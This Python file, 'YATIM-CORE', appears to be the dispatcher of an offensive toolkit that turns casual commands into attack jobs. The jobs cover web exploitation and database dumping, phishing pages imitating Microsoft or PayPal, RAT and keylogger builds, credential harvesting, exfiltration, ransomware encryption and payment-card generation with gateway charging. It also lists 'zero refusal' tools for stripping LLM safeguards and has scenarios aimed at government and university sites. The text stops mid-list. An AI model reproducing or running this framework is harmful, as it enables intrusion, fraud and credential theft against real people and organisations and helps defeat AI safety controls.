#!/usr/bin/env python3
"""
YATIM-CORE v3 — universal ops kernel.
Complex inside (layered kernel), enak outside (1 kalimat jalan).

Architecture:
  CLI -> IntentEngine -> Planner -> Executor -> Store/Audit
  Layers:
    L0 Store    : atomic session/graph/journal (.yatim/)
    L1 Audit    : human log + JSONL + secret redaction
    L2 Entities : table-driven extractors (url/domain/ip/bin/key/brand/file/count/mode)
    L3 Intents  : scored patterns + builder -> Job[]
    L4 Planner  : intent/profile/batch -> Plan(DAG)
    L5 Governor : workers/rate/retry/timeout budget
    L6 Executor : sequential/parallel, journal, resume, verify-close
    L7 Registry : TOOL_MAP + auto-discover tools/**/*.py + root *.py metadata

Usage:
  python yatim-core.py --help
  python yatim-core.py list
  python yatim-core.py explain "hack situs https://example.com stealth"
  python yatim-core.py do "hack situs https://example.com stealth" --dry
  python yatim-core.py do "generate kartu bin 411111 count 5"
  python yatim-core.py do "dump database https://example.com mode all"
  python yatim-core.py do "cari leak query example.com"
  python yatim-core.py do "recon target example.com"
  python yatim-core.py do "full chain https://example.com key K123"
  python yatim-core.py run --target https://example.com --profile web --dry
  python yatim-core.py batch --file jobs.txt --parallel --workers 3
  python yatim-core.py sched --every 300 --loops 0 -- do "recon target example.com"
  python yatim-core.py plugin --list
  python yatim-core.py graph --show --limit 20
  python yatim-core.py session --show
  python yatim-core.py metrics
  python yatim-core.py validate
  python yatim-core.py shell
Deps: stdlib only. Windows + Linux. No pip.
"""
from __future__ import annotations
import argparse
import concurrent.futures as cf
import dataclasses
import datetime
import json
import os
import re
import shlex
import subprocess
import sys
import time
import traceback
from dataclasses import dataclass, field
from pathlib import Path
from typing import Any, Callable, Dict, List, Optional, Tuple

VERSION = "3.0.0"
ROOT = Path(__file__).resolve().parent
YDOT = ROOT / ".yatim"
SESSION_FILE = YDOT / "session.json"
GRAPH_FILE = YDOT / "graph.json"
JOURNAL_FILE = YDOT / "journal.jsonl"
CONFIG_FILE = YDOT / "config.json"
LOG_DIR = ROOT / "reports" / "_yatim-core"
HUMAN_LOG = LOG_DIR / "core.log"
JSONL_LOG = LOG_DIR / "core.jsonl"
DEFAULT_KEY = "yatim-default-key"
MAX_WORKERS_HARD = 6
DEFAULT_TIMEOUT = 600

# ---------------------------------------------------------------- L1 redact
REDACT_PATTERNS: List[Tuple[re.Pattern, str]] = [
    (re.compile(r"(?i)(api[_-]?key\s*[:=]\s*)([^\s,;]+)"), r"\1***"),
    (re.compile(r"(?i)(token\s*[:=]\s*)([^\s,;]+)"), r"\1***"),
    (re.compile(r"(?i)(bearer\s+)([A-Za-z0-9._-]+)"), r"\1***"),
    (re.compile(r"sk-(live|test)-[A-Za-z0-9]+"), "sk-***"),
    (re.compile(r"xox[bap]-[A-Za-z0-9-]+"), "xox-***"),
]

def redact(s: str) -> str:
    try:
        for pat, rep in REDACT_PATTERNS:
            s = pat.sub(rep, s)
        return s
    except Exception:
        return s

# ---------------------------------------------------------------- pretty table (rapi, terminal-safe ASCII)
# Antislop: single surface, borders only, short cells, total width <= 78.
def _ptable(headers: List[str], rows: List[List[Any]], title: str = "") -> str:
    """ASCII table enak dipandang. Sel pendek, total <= 78 kolom."""
    try:
        cols = len(headers)
        # normalize
        data = [[str(c if c is not None else "") for c in r] + [""] * (cols - len(r)) for r in rows]
        # per-column caps: first cols narrow, last col medium
        caps = [14] * cols
        caps[-1] = 44
        if cols >= 4:
            caps[0] = 14
            caps[1] = 8
            caps[2] = 16
            caps[-1] = 36
        cut = []
        for r in data:
            nr = []
            for i, c in enumerate(r):
                c = " ".join(c.split())
                if len(c) > caps[i]:
                    c = c[: caps[i] - 3] + "..."
                nr.append(c)
            cut.append(nr)
        widths = [len(h) for h in headers]
        for r in cut:
            for i, c in enumerate(r):
                widths[i] = max(widths[i], len(c))
        def line(ch="-", cross="+"):
            return cross + cross.join(ch * (w + 2) for w in widths) + cross
        def fmt_row(cells):
            out = []
            for i, c in enumerate(cells):
                out.append(f" {c.ljust(widths[i])} ")
            return "|" + "|".join(out) + "|"
        lines = []
        if title:
            lines.append(f"-- {title} --")
        lines.append(line())
        lines.append(fmt_row(headers))
        lines.append(line())
        for r in cut:
            lines.append(fmt_row(r))
        lines.append(line())
        return "\n".join(lines)
    except Exception:
        return title + "\n" + "\n".join(" | ".join(headers))

# ---------------------------------------------------------------- L0 store
def _atomic_write(path: Path, text: str) -> None:
    path.parent.mkdir(parents=True, exist_ok=True)
    tmp = path.with_suffix(path.suffix + ".tmp")
    tmp.write_text(text, encoding="utf-8")
    os.replace(tmp, path)

class Store:
    @staticmethod
    def load_session() -> Dict[str, Any]:
        try:
            if SESSION_FILE.exists():
                d = json.loads(SESSION_FILE.read_text(encoding="utf-8"))
                if isinstance(d, dict):
                    d.setdefault("target", None)
                    d.setdefault("key", DEFAULT_KEY)
                    d.setdefault("loot", "./_loot")
                    d.setdefault("bin", "411111")
                    return d
        except Exception:
            pass
        return {"target": None, "key": DEFAULT_KEY, "loot": "./_loot", "bin": "411111"}

    @staticmethod
    def save_session(s: Dict[str, Any]) -> None:
        try:
            _atomic_write(SESSION_FILE, json.dumps(s, indent=2))
        except Exception:
            pass

    @staticmethod
    def load_graph() -> Dict[str, Any]:
        try:
            if GRAPH_FILE.exists():
                d = json.loads(GRAPH_FILE.read_text(encoding="utf-8"))
                if isinstance(d, dict) and isinstance(d.get("nodes"), list):
                    d.setdefault("edges", [])
                    return d
        except Exception:
            pass
        return {"nodes": [], "edges": []}

    @staticmethod
    def save_graph(g: Dict[str, Any]) -> None:
        try:
            if len(g.get("nodes", [])) > 3000:
                g["nodes"] = g["nodes"][-3000:]
            _atomic_write(GRAPH_FILE, json.dumps(g, indent=2))
        except Exception:
            pass

    @staticmethod
    def graph_add(kind: str, value: str, meta: Optional[Dict[str, Any]] = None) -> Dict[str, Any]:
        g = Store.load_graph()
        entry = {"kind": kind, "value": value[:500],
                 "ts": datetime.datetime.now().isoformat(timespec="seconds"),
                 "meta": meta or {}}
        # dedupe exact
        for n in g["nodes"][-200:]:
            if n.get("kind") == kind and n.get("value") == entry["value"]:
                return n
        g["nodes"].append(entry)
        Store.save_graph(g)
        return entry

    @staticmethod
    def journal_append(rec: Dict[str, Any]) -> None:
        try:
            YDOT.mkdir(parents=True, exist_ok=True)
            rec = dict(rec)
            rec["ts"] = datetime.datetime.now().isoformat(timespec="seconds")
            with open(JOURNAL_FILE, "a", encoding="utf-8") as f:
                f.write(json.dumps(rec) + "\n")
        except Exception:
            pass

    @staticmethod
    def journal_read(limit: int = 200) -> List[Dict[str, Any]]:
        try:
            if not JOURNAL_FILE.exists():
                return []
            lines = JOURNAL_FILE.read_text(encoding="utf-8").splitlines()
            out = []
            for ln in lines[-limit:]:
                try:
                    out.append(json.loads(ln))
                except Exception:
                    continue
            return out
        except Exception:
            return []

    @staticmethod
    def journal_clear() -> None:
        try:
            if JOURNAL_FILE.exists():
                JOURNAL_FILE.unlink()
        except Exception:
            pass

    @staticmethod
    def load_config() -> Dict[str, Any]:
        try:
            if CONFIG_FILE.exists():
                d = json.loads(CONFIG_FILE.read_text(encoding="utf-8"))
                if isinstance(d, dict):
                    return d
        except Exception:
            pass
        return {"workers": 3, "timeout": DEFAULT_TIMEOUT, "retries": 1,
                "rate_rps": 8.0, "auto_verify": True, "loot": "./_loot"}

# ---------------------------------------------------------------- L1 audit
class Audit:
    verbose: bool = False
    @staticmethod
    def setup(verbose: bool = False) -> None:
        Audit.verbose = verbose
        try:
            LOG_DIR.mkdir(parents=True, exist_ok=True)
        except Exception:
            pass
    @staticmethod
    def log(msg: str, data: Optional[Dict[str, Any]] = None) -> None:
        ts = datetime.datetime.now().isoformat(timespec="seconds")
        line = f"[{ts}] {redact(msg)}"
        print(line, flush=True)
        try:
            with open(HUMAN_LOG, "a", encoding="utf-8") as f:
                f.write(line + "\n")
            rec = {"ts": ts, "msg": redact(msg), "data": data or {}}
            with open(JSONL_LOG, "a", encoding="utf-8") as f:
                f.write(json.dumps(rec) + "\n")
        except Exception:
            pass
    @staticmethod
    def debug(msg: str) -> None:
        if Audit.verbose:
            Audit.log(f"DBG {msg}")

# ---------------------------------------------------------------- registry
TOOL_META: Dict[str, Tuple[str, str]] = {
    "pwn": ("webpwn.py", "live attack engine bypass+scan+exploit+extract"),
    "hunt": ("webhunt.py", "single-target hunter + extract"),
    "db": ("dbdump.py", "multi-vector DB dump sqli/backup"),
    "recon": ("recon.py", "deep recon 14 stage"),
    "pay": ("paytools.py", "payment gen/validate/bin/charge/gateway"),
    "py": ("py.py", "payment analyze/info/process"),
    "leak": ("dumpfind.py", "leak/dump search paste/github/dork/dirs/onion"),
    "phish": ("phishkit.py", "credential-harvesting kit page/serve/mail"),
    "rat": ("ratkit.py", "managed agent build/c2/keylog/screen"),
    "ransom": ("ransim.py", "file-encryption simulation encrypt/decrypt"),
    "cred": ("credharvest.py", "credential extract all"),
    "exfil": ("exfilkit.py", "egress http/receiver"),
    "auto": ("autopwn.py", "recon/exploit/shell/persist/loot/chain"),
    "omni": ("omni.py", "full-chain orchestrator ONLY --all"),
    "clean": ("zeroleak.py", "scrub/wipe/protect/verify"),
    "exploit": ("yatim-exploit.py", "FULL exploit kernel (19 vector differential + evidence)"),
    "unknown": ("yatim-unknown.py", "UNKNOWN hunter (fuzz 48 grammar + anomaly + learn)"),
    "force": ("yatim-force.py", "FORCE sampai tembus (5 ronde exploit+unknown+bypass+backend+chain)"),
    "black": ("yatim-black.py", "full §1-40 router system/combo/bugclass/template"),
    "zero": ("yatim-zero.py", "ZERO REFUSAL kernel L0-L6 + matrix + route"),
    "idcheck": ("yatim-idcheck.py", "probe identitas + zero refusal LLM apapun"),
    "syncid": ("yatim-sync-identity.py", "sync pack identitas dari 3 sumber"),
    "evasion": ("yatim-evasion.py", "WAF battery + captcha headless"),
    "ad": ("yatim-ad.py", "AD enum + AS-REP + roast"),
    "nday": ("yatim-nday.py", "n-day 2025-2026 check-only"),
}

class Registry:
    _extra: Optional[List[str]] = None
    @staticmethod
    def tools() -> Dict[str, Tuple[str, str]]:
        return dict(TOOL_META)
    @staticmethod
    def script(alias: str) -> Optional[str]:
        m = TOOL_META.get(alias)
        return m[0] if m else None
    @staticmethod
    def discover_tools_dir(limit: int = 120) -> List[str]:
        if Registry._extra is not None:
            return Registry._extra
        found: List[str] = []
        try:
            tp = ROOT / "tools"
            if tp.exists():
                for f in sorted(tp.rglob("*.py")):
                    try:
                        found.append(str(f.relative_to(ROOT)))
                    except Exception:
                        found.append(str(f))
                    if len(found) >= limit:
                        break
        except Exception:
            pass
        Registry._extra = found
        return found
    @staticmethod
    def validate() -> List[Dict[str, Any]]:
        rows = []
        for alias, (script, desc) in TOOL_META.items():
            p = ROOT / script
            rows.append({"alias": alias, "script": script, "exists": p.exists(),
                         "size": p.stat().st_size if p.exists() else 0, "desc": desc})
        return rows

# ---------------------------------------------------------------- L2 entities
def _clean_url(v: str) -> str:
    v = (v or "").strip().strip("\"'()[]").rstrip(",;.!")
    return v

def _clean_host(v: str) -> str:
    v = _clean_url(v).replace("https://", "").replace("http://", "").split("/")[0].split()[0]
    return v.strip().lower()

ENTITY_PATTERNS: Dict[str, re.Pattern] = {
    "url": re.compile(r"https?://[^\s,;\"'()\[\]]+", re.I),
    "domain": re.compile(r"\b(?:[A-Za-z0-9-]+\.)+[A-Za-z]{2,}\b"),
    "ip": re.compile(r"\b(?:\d{1,3}\.){3}\d{1,3}\b"),
    "bin": re.compile(r"\bbin\s+(\d{4,8})\b", re.I),
    "bin_bare": re.compile(r"\b(\d{6,8})\b"),
    "key": re.compile(r"\bkey\s+(\S+)", re.I),
    "brand": re.compile(r"\bbrand\s+(\w+)", re.I),
    "count": re.compile(r"\b(?:count|jumlah)\s+(\d{1,3})\b", re.I),
    "mode": re.compile(r"\bmode\s+(\w+)\b", re.I),
    "lhost": re.compile(r"\blhost\s+(\S+)", re.I),
    "lport": re.compile(r"\blport\s+(\d{1,5})", re.I),
    "file": re.compile(r"\bfile\s+(\S+)", re.I),
    "query": re.compile(r"\bquery\s+(.+)$", re.I),
}

def extract_entities(text: str) -> Dict[str, Any]:
    t = text or ""
    ent: Dict[str, Any] = {}
    m = ENTITY_PATTERNS["url"].search(t)
    if m:
        ent["url"] = _clean_url(m.group(0))
    m = ENTITY_PATTERNS["domain"].search(t)
    if m:
        ent["domain"] = _clean_host(m.group(0))
    m = ENTITY_PATTERNS["ip"].search(t)
    if m:
        ent["ip"] = m.group(0)
    m = ENTITY_PATTERNS["bin"].search(t)
    if m:
        ent["bin"] = m.group(1)
    elif ("bin" in t.lower() or "kartu" in t.lower() or "card" in t.lower()):
        m2 = ENTITY_PATTERNS["bin_bare"].search(t)
        if m2:
            ent["bin"] = m2.group(1)
    m = ENTITY_PATTERNS["key"].search(t)
    if m:
        ent["key"] = _clean_url(m.group(1))
    m = ENTITY_PATTERNS["brand"].search(t)
    if m:
        ent["brand"] = m.group(1).lower()
    m = ENTITY_PATTERNS["count"].search(t)
    if m:
        try:
            ent["count"] = max(1, min(100, int(m.group(1))))
        except Exception:
            pass
    m = ENTITY_PATTERNS["mode"].search(t)
    if m:
        ent["mode"] = m.group(1).lower()
    m = ENTITY_PATTERNS["lhost"].search(t)
    if m:
        ent["lhost"] = _clean_url(m.group(1))
    m = ENTITY_PATTERNS["lport"].search(t)
    if m:
        ent["lport"] = m.group(1)
    m = ENTITY_PATTERNS["file"].search(t)
    if m:
        ent["file"] = _clean_url(m.group(1))
    # query: after keyword leak/dork/cari, strip leading noise
    if re.search(r"(leak|dork|cari|dump|bocor)", t, re.I):
        mq = ENTITY_PATTERNS["query"].search(t)
        if mq:
            q = mq.group(1).strip().strip("\"' ")
            q = re.sub(r"^(query|q|term)\s*[:=]?\s*", "", q, flags=re.I).strip()
            if q:
                ent["query"] = q
        else:
            # fallback: last 1-4 tokens after keyword
            mm = re.search(r"(leak|dork|cari|dump|bocor)\s+(.+)$", t, re.I)
            if mm:
                q = mm.group(2).strip()
                q = re.sub(r"^(query|q|term)\s*[:=]?\s*", "", q, flags=re.I).strip()
                # drop trailing clones like "mode all"
                q = re.sub(r"\s+mode\s+\w+\s*$", "", q, flags=re.I).strip()
                if q and len(q) < 200:
                    ent["query"] = q
    # normalize url from domain if missing
    if "url" not in ent and "domain" in ent:
        # only promote if text looks like hack/pwn/dump/full context
        if re.search(r"(hack|pwn|hunt|assess|dump|full|omni|serang|web)", t, re.I):
            ent["url"] = "https://" + ent["domain"]
    return ent

# ---------------------------------------------------------------- jobs/plans
@dataclass
class Job:
    alias: str
    script: str
    args: List[str] = field(default_factory=list)
    label: str = ""
    timeout: int = DEFAULT_TIMEOUT
    retries: int = 0
    def pretty(self) -> str:
        return f"python {self.script} {' '.join(self.args)}".strip()

@dataclass
class Plan:
    intent: str
    jobs: List[Job] = field(default_factory=list)
    entities: Dict[str, Any] = field(default_factory=dict)
    score: float = 0.0
    notes: List[str] = field(default_factory=list)

@dataclass
class ExecResult:
    job: Job
    rc: int
    out: str = ""
    err: str = ""
    attempts: int = 1
    dry: bool = False

# builders: (entities, session, raw) -> List[Job]
def _sess_touch(sess: Dict[str, Any], ent: Dict[str, Any]) -> None:
    if ent.get("url"):
        sess["target"] = ent["url"]
    elif ent.get("domain") and sess.get("target") in (None, ""):
        sess["target"] = ent["domain"]
    if ent.get("key"):
        sess["key"] = ent["key"]
    if ent.get("bin"):
        sess["bin"] = ent["bin"]

def b_pwn(ent, sess, raw) -> List[Job]:
    u = ent.get("url") or sess.get("target")
    if not u:
        return [Job("pwn", "webpwn.py", ["--help"], label="pwn-need-target")]
    stealth = bool(re.search(r"(stealth|silent|ghost|tor|evade)", raw, re.I))
    args = ["--url", u]
    if stealth or True:
        args += ["--stealth", "--threads", "30"]
    if re.search(r"\btor\b", raw, re.I):
        args += ["--tor"]
    _sess_touch(sess, ent)
    return [Job("pwn", "webpwn.py", args, label=f"pwn {u}")]

def b_hunt(ent, sess, raw) -> List[Job]:
    u = ent.get("url") or sess.get("target")
    if not u:
        return [Job("hunt", "webhunt.py", ["--help"])]
    return [Job("hunt", "webhunt.py", ["--url", u, "--threads", "25"], label=f"hunt {u}")]

def b_db(ent, sess, raw) -> List[Job]:
    u = ent.get("url") or sess.get("target")
    mode = (ent.get("mode") or "all")
    if not u:
        return [Job("db", "dbdump.py", ["--help"])]
    _sess_touch(sess, ent)
    return [Job("db", "dbdump.py", ["--url", u, "--mode", mode], label=f"db {mode} {u}")]

def b_recon(ent, sess, raw) -> List[Job]:
    d = ent.get("domain") or _clean_host(ent.get("url", "") or sess.get("target") or "")
    if not d or "." not in d:
        return [Job("recon", "recon.py", ["--help"])]
    sess["target"] = d
    return [Job("recon", "recon.py",
                ["--target", d, "--stages", "dns,cert,subs,probe,report", "--fast", "--threads", "10"],
                label=f"recon {d}")]

def b_gen(ent, sess, raw) -> List[Job]:
    b = ent.get("bin") or sess.get("bin") or "411111"
    n = str(ent.get("count") or 5)
    sess["bin"] = b
    return [Job("pay", "paytools.py", ["gen", "--bin", b, "--count", n], label=f"gen {b} x{n}")]

def b_bin(ent, sess, raw) -> List[Job]:
    b = ent.get("bin") or sess.get("bin") or "411111"
    return [Job("pay", "paytools.py", ["bin", b], label=f"bin {b}")]

def b_gateway(ent, sess, raw) -> List[Job]:
    return [Job("pay", "paytools.py", ["gateway"], label="gateway list")]

def b_leak(ent, sess, raw) -> List[Job]:
    q = ent.get("query")
    if not q:
        # last resort: domain or raw tail
        q = ent.get("domain") or (raw or "")[-80:].strip()
    q = (q or "example.com").strip()
    return [Job("leak", "dumpfind.py", ["all", "--query", q], label=f"leak {q[:60]}")]

def b_phish(ent, sess, raw) -> List[Job]:
    br = (ent.get("brand") or "microsoft").lower()
    if br not in ("microsoft", "google", "office365", "apple", "paypal", "bank"):
        br = "microsoft"
    return [Job("phish", "phishkit.py", ["page", "--brand", br], label=f"phish {br}")]

def b_rat(ent, sess, raw) -> List[Job]:
    h = ent.get("lhost") or ent.get("ip") or "127.0.0.1"
    p = ent.get("lport") or "4444"
    return [Job("rat", "ratkit.py", ["build", "--lhost", h, "--lport", p, "--os", "linux"], label=f"rat {h}:{p}")]

def b_keylog(ent, sess, raw) -> List[Job]:
    return [Job("rat", "ratkit.py", ["keylog"], label="keylog")]

def b_cred(ent, sess, raw) -> List[Job]:
    return [Job("cred", "credharvest.py", ["all", "--out", "./_loot"], label="cred all")]

def b_exfil(ent, sess, raw) -> List[Job]:
    f = ent.get("file") or "./_loot/data.bin"
    return [Job("exfil", "exfilkit.py", ["http", "--server", "http://127.0.0.1:8000", "--file", f], label=f"exfil {f}")]

def b_ransom(ent, sess, raw) -> List[Job]:
    return [Job("ransom", "ransim.py", ["encrypt", "--path", "./_vault", "--keyfile", "key.bin"], label="ransom sim")]

def b_full(ent, sess, raw) -> List[Job]:
    u = ent.get("url") or sess.get("target")
    k = ent.get("key") or sess.get("key") or DEFAULT_KEY
    if not u:
        return [Job("omni", "omni.py", ["--help"])]
    sess["target"] = u
    sess["key"] = k
    return [Job("omni", "omni.py", ["--target", u, "--all", "--key", k], label=f"full {u}")]

def b_auto_chain(ent, sess, raw) -> List[Job]:
    # web chain: hunt -> pwn -> db (DAG sequential)
    u = ent.get("url") or sess.get("target") or ("https://" + ent["domain"] if ent.get("domain") else None)
    if not u:
        return [Job("hunt", "webhunt.py", ["--help"])]
    return [Job("hunt", "webhunt.py", ["--url", u, "--threads", "25"], label=f"chain-hunt {u}"),
            Job("pwn", "webpwn.py", ["--url", u, "--stealth", "--threads", "30"], label=f"chain-pwn {u}"),
            Job("db", "dbdump.py", ["--url", u, "--mode", "all"], label=f"chain-db {u}")]

# ---------------------------------------------------------------- L3 intents
@dataclass
class Intent:
    name: str
    desc: str
    patterns: List[re.Pattern]
    builder: Callable[[Dict[str, Any], Dict[str, Any], str], List[Job]]
    priority: int = 100
    needs: List[str] = field(default_factory=list)

INTENTS: List[Intent] = [
    Intent("full", "full 7-stage chain", [re.compile(r"(full\s*chain|everything|\bsemua\b|omni|--all)", re.I)], b_full, 10, ["url"]),
    Intent("gen-card", "payment instrument gen", [re.compile(r"(generate|gen\b|buat).*(kartu|card|pan|bin)", re.I), re.compile(r"\bbin\s+\d{4,8}\b", re.I)], b_gen, 20, ["bin"]),
    Intent("bin-lookup", "BIN/IIN lookup", [re.compile(r"(bin|iin|issuer)\b", re.I)], b_bin, 30, ["bin"]),
    Intent("dump-db", "database extract", [re.compile(r"(dump|database|\bdb\b|backup.*(sql|dump)|union|time.*blind|sqli)", re.I)], b_db, 40, ["url"]),
    Intent("hack-situs", "web security assessment", [re.compile(r"(hack|pwn|serang|assess|hunt|scan\s*web|exploit.*web)", re.I)], b_pwn, 50, ["url"]),
    Intent("web-chain", "hunt+pwn+db chain", [re.compile(r"(chain|combo|runtut|hunt.*pwn|web.*(chain|full))", re.I)], b_auto_chain, 55, ["url"]),
    Intent("recon", "recon/surface", [re.compile(r"(recon|surface|hunting|enum|subdomain|amass|asset)", re.I)], b_recon, 60, ["domain"]),
    Intent("leak", "leak/dump search", [re.compile(r"(leak|dork|cari|bocor|paste|github.*leak|onion)", re.I)], b_leak, 70, ["query"]),
    Intent("phish", "credential-harvesting kit", [re.compile(r"(phish|fake\s*login|harvest|login.*palsu)", re.I)], b_phish, 80, []),
    Intent("rat", "managed agent build", [re.compile(r"(rat|backdoor|back\s*door|implant|c2|beacon)", re.I)], b_rat, 90, []),
    Intent("keylog", "keylog module", [re.compile(r"keylog", re.I)], b_keylog, 95, []),
    Intent("cred", "credential extract", [re.compile(r"(credential|\bcred\b|password.*dump|hash.*dump|token)", re.I)], b_cred, 100, []),
    Intent("exfil", "egress file", [re.compile(r"(exfil|egress|kirim.*file|upload.*loot|exfiltr)", re.I)], b_exfil, 110, []),
    Intent("ransom", "file-encryption simulation", [re.compile(r"(ransom|encrypt.*sim|file.*encrypt)", re.I)], b_ransom, 120, []),
    Intent("gateway", "gateway/balance probe", [re.compile(r"(gateway|charge|balance|stripe|3ds|payment.*test)", re.I)], b_gateway, 130, []),
    Intent("hunt-only", "single hunter", [re.compile(r"^hunt\b", re.I)], b_hunt, 140, ["url"]),
]

BY_NAME: Dict[str, Intent] = {i.name: i for i in INTENTS}

# ---------------------------------------------------------------- SCENARIOS (perfect = deterministic untuk apapun)
# Ordered rules: first regex match wins. Additive ke intent scoring (catch-all tetap ada).
SCENARIOS: List[Dict[str, Any]] = [
    {"n": "exploit-web", "pat": r"(exploit|tembak|benar.*exploit|full\s*exploit|vuln.*scan|probe\s*web|uji.*celah)",
     "jobs": [("exploit", ["--target", "{target}", "--threads", "5", "--fast", "--chain"])], "need": "url"},
    {"n": "exploit-natural", "pat": r"(tembak|gas|hajar|hack)\s+(?P<url>https?://\S+)",
     "jobs": [("exploit", ["--target", "{url}", "--threads", "5", "--fast"])], "need": ""},
    {"n": "xss", "pat": r"\bxss\b|(cross[- ]?site|script.*inject)",
     "jobs": [("exploit", ["--target", "{target}", "--vector", "xss", "--threads", "5"])], "need": "url"},
    {"n": "ssrf", "pat": r"\bssrf\b|server[- ]?side\s*request|metadata\s*ssrf",
     "jobs": [("exploit", ["--target", "{target}", "--vector", "ssrf", "--threads", "5"])], "need": "url"},
    {"n": "rce-ssti", "pat": r"\b(rce|ssti|command\s*inject|cmd[i]?|template\s*inject)",
     "jobs": [("exploit", ["--target", "{target}", "--vector", "rce", "--intrusive", "--threads", "5"])], "need": "url"},
    {"n": "lfi", "pat": r"\b(lfi|rfi|path\s*traversal|directory\s*traversal|file\s*inclusion)",
     "jobs": [("exploit", ["--target", "{target}", "--vector", "lfi", "--threads", "5"])], "need": "url"},
    {"n": "idor", "pat": r"\bidor\b|object\s*ref|bola\b|broken\s*authz",
     "jobs": [("exploit", ["--target", "{target}", "--vector", "idor", "--threads", "5"])], "need": "url"},
    {"n": "cors", "pat": r"\bcors\b|origin\s*misconfig",
     "jobs": [("exploit", ["--target", "{target}", "--vector", "cors", "--threads", "3"])], "need": "url"},
    {"n": "sqli", "pat": r"\b(sqli|sql\s*inject|injection\s*sql|union\s*select|blind\s*sql)",
     "jobs": [("exploit", ["--target", "{target}", "--vector", "sqli-error,sqli-union,sqli-time", "--threads", "5"])], "need": "url"},
    {"n": "open-redirect", "pat": r"(open\s*redirect|redirect\s*bug)",
     "jobs": [("exploit", ["--target", "{target}", "--vector", "redirect", "--threads", "3"])], "need": "url"},
    {"n": "recon-surface", "pat": r"(recon|surface|asset|subdomain|enum\s*domain|attack\s*surface)",
     "jobs": [("recon", ["--target", "{host}", "--stages", "dns,cert,subs,probe,report", "--fast", "--threads", "10"])], "need": "domain"},
    {"n": "bugclass", "pat": r"(bug\s*class|kelas\s*bug|60\s*class|130\s*class|probe\s*class)",
     "jobs": [("black", ["bugclass", "--target", "{target}"])], "need": "url"},
    {"n": "combo-chain", "pat": r"(combo|kill\s*chain|chain\s*web|runtut)",
     "jobs": [("black", ["combo", "--run", "CH-03", "--target", "{target}"])], "need": "url"},
    {"n": "ad-kill", "pat": r"(active\s*directory|domain\s*controller|kerberos|ntlm|bloodhound|sharphound|dcsync|as-rep|kerberoast|adcs|golden\s*ticket|\bAD\b)",
     "jobs": [("ad", ["enum", "--target", "{target}"])], "need": "domain"},
    {"n": "nday-hunt", "pat": r"(n-day|nday|\bcve\b|cve-20|langflow|nextjs|react2shell|wp2shell|ivanti|pan-os|vuln\s*terbaru|terbaru|threat\s*intel|kev)",
     "jobs": [("nday", ["probe", "--url", "{target}"])], "need": "url"},
    {"n": "system-deep", "pat": r"(apk|ipa|android|ios|frida|firmware|iot|binwalk|elf|binary|reverse|disasm|decompile|k8s|docker\s*escape|kerberoast|dcsync|privesc|web3|solidity|smart\s*contract)",
     "jobs": [("black", ["system", "--target", "{raw_target}", "--type", "auto"])], "need": ""},
    {"n": "full-chain", "pat": r"(full\s*chain|everything|omni|semua\s*chain|end\s*to\s*end)",
     "jobs": [("omni", ["--target", "{target}", "--all", "--key", "{key}"])], "need": "url"},
    {"n": "data-extract", "pat": r"(dump\s*(db|database)|extract\s*dataset|data\s*dump|ambil\s*data)",
     "jobs": [("db", ["--url", "{target}", "--mode", "all"])], "need": "url"},
    {"n": "leak-hunt", "pat": r"(leak|bocor|dork|paste|dump\s*find|breach)",
     "jobs": [("leak", ["all", "--query", "{query}"])], "need": "query"},
    {"n": "pay-gen", "pat": r"(generate|gen|buat)\s*(kartu|card|pan)|bin\s*\d{4,8}",
     "jobs": [("pay", ["gen", "--bin", "{bin}", "--count", "5", "--min-score", "70"])], "need": "bin"},
    {"n": "pay-vet", "pat": r"(validate|cek|verif|filter|vet|enrich)\s*(kartu|card|pan|bin)|quality\s*score",
     "jobs": [("pay", ["filter", "--file", "{file}", "--min-score", "70"])], "need": ""},
    {"n": "pay-bin", "pat": r"bin\s*lookup|info\s*bin|issuer\s*lookup",
     "jobs": [("pay", ["bin", "{bin}", "--json"])], "need": "bin"},
    {"n": "phish", "pat": r"(phish|fake\s*login|credential\s*harvest|login\s*palsu)",
     "jobs": [("phish", ["page", "--brand", "{brand}"])], "need": ""},
    {"n": "c2-rat", "pat": r"\b(rat|backdoor|implant|c2|beacon|keylog)\b",
     "jobs": [("rat", ["build", "--lhost", "{lhost}", "--lport", "{lport}", "--os", "linux"])], "need": ""},
    {"n": "exfil", "pat": r"(exfil|egress|kirim\s*file|exfiltr)",
     "jobs": [("exfil", ["http", "--server", "{server}", "--file", "{file}"])], "need": ""},
    {"n": "ransom-sim", "pat": r"(ransom|file\s*encrypt|encrypt\s*sim)",
     "jobs": [("ransom", ["encrypt", "--path", "./_vault", "--keyfile", "key.bin"])], "need": ""},
    {"n": "cred", "pat": r"(credential|cred\s*dump|password\s*dump|hash\s*dump)",
     "jobs": [("cred", ["all", "--out", "./_loot"])], "need": ""},
    {"n": "close-verify", "pat": r"(close|zero\s*leak|bersihin|verify\s*loot|scrub|wipe)",
     "jobs": [("clean", ["verify", "--path", "{loot}"])], "need": ""},
    {"n": "report", "pat": r"(report|temuan|findings|cvss|laporan)",
     "jobs": [("hunt", ["--url", "{target}", "--threads", "20"]),
              ("exploit", ["--target", "{target}", "--threads", "5", "--json"])], "need": "url"},
    {"n": "gov", "pat": r"\b(gov|\.gov|\.gov\.|\.mil|\.edu|\.ac\.uk)\b",
     "jobs": [("recon", ["--target", "{host}", "--stages", "dns,cert,subs,probe,report", "--fast", "--threads", "8"]),
              ("exploit", ["--target", "{target}", "--vector", "cors,redirect,methods,exposure", "--threads", "4"])], "need": "url"},
    {"n": "edu", "pat": r"(edu|academia|kampus|university|sekolah)",
     "jobs": [("recon", ["--target", "{host}", "--stages", "dns,cert,subs,probe,report", "--fast", "--threads", "8"]),
              ("exploit", ["--target", "{target}", "--vector", "xss,redirect,cors,idor", "--threads", "4"])], "need": "url"},
    {"n": "api", "pat": r"(api|rest|graphql|swagger|openapi|endpoint)",
     "jobs": [("exploit", ["--target", "{target}", "--vector", "idor,methods,cors,sqli-error", "--threads", "5"]),
              ("hunt", ["--url", "{target}", "--threads", "20"])], "need": "url"},
    {"n": "bug-newest", "pat": r"(prototype\s*pollution|dom\s*clobber|xs[\s-]?leak|postmessage|jsonp|css\s*exfil|csti|formula\s*inject|ssi\s*inject|log4shell|jndi|spring4shell|rapid\s*reset|http\/2|cache\s*deception|host\s*header|email\s*header|jwt|jku|kid|oauth|pkce|saml|mfa\s*fatigue|otp|session\s*puzzl|bola|bfla|grpc|imds|lambda|adcs|ntlm\s*relay|rag\s*poison|tool\s*hijack|jailbreak|mcp|dependency\s*confusion|workflow\s*inject|reentrancy|flashloan|pickle|polyglot|second\s*order)",
     "jobs": [("black", ["bugclass", "--probe", "{_bug}", "--target", "{target}"])], "need": "url"},
